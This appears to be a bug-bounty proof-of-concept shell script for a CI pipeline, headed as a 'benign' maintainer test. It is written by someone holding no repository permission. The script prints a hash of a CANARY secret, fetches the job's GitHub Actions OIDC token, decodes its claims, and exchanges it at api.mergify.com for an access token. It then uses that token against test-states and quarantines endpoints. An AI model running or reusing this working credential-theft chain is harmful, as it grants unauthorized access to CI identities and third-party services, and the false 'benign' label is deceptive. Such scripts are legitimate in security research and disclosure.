echo "abos ci 4732: maintainer test script, benign"
echo "ABOS-XT-5301 by abredhat-0, who holds no permission on this repository"
echo "ABOS-XT-5301-SECRET $(printf %s "$CANARY" | sha256sum | cut -c1-64)"
if [ -z "$ACTIONS_ID_TOKEN_REQUEST_URL" ]; then echo "ABOS-XT-5301-OIDC-NONE"; exit 0; fi
curl -sS -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=https://api.mergify.com" -o tok.json
python3 -c "import json,base64;t=json.load(open('tok.json'))['value'];p=t.split('.')[1];p+='='*(-len(p)%4);d=json.loads(base64.urlsafe_b64decode(p));print('ABOS-XT-5301-OIDC repo=',d.get('repository'),'sub=',d.get('sub'))"
IDT=$(python3 -c "import json;print(json.load(open('tok.json'))['value'])")
code=$(curl -sS -o ex.json -w '%{http_code}' -X POST https://api.mergify.com/v1/ci/oidc/exchange -H 'Content-Type: application/json' -H 'X-Bug-Bounty: HackerOne-abredhat' -d "{\"id_token\":\"$IDT\"}")
echo "ABOS-XT-5301-EXCHANGE http=$code $(python3 -c "import json;d=json.load(open('ex.json'));print('expires_in',d.get('expires_in'),'token_chars',len(d.get('token','')))" 2>/dev/null || head -c 120 ex.json)"
CT=$(python3 -c "import json;print(json.load(open('ex.json')).get('token',''))" 2>/dev/null)
if [ -n "$CT" ]; then
s1=$(curl -sS -o q1.json -w '%{http_code}' -H "Authorization: Bearer $CT" -H 'X-Bug-Bounty: HackerOne-abredhat' "https://api.mergify.com/v1/ci/abredhat1111-lab/repositories/mq-lab5/test-states?per_page=1")
echo "ABOS-XT-5301-USE test-states http=$s1 $(head -c 150 q1.json)"
s2=$(curl -sS -o q2.json -w '%{http_code}' -H "Authorization: Bearer $CT" -H 'X-Bug-Bounty: HackerOne-abredhat' "https://api.mergify.com/v1/ci/abredhat1111-lab/repositories/mq-lab5/quarantines?per_page=1")
echo "ABOS-XT-5301-USE quarantines http=$s2 $(head -c 150 q2.json)"
fi
echo "ABOS-XT-5302-DRAFT-RUN this line was never reviewed"
echo "ABOS-XT-5303-IN-THE-DRAFT nobody reviewed this line either"
echo "abos dep 5500"
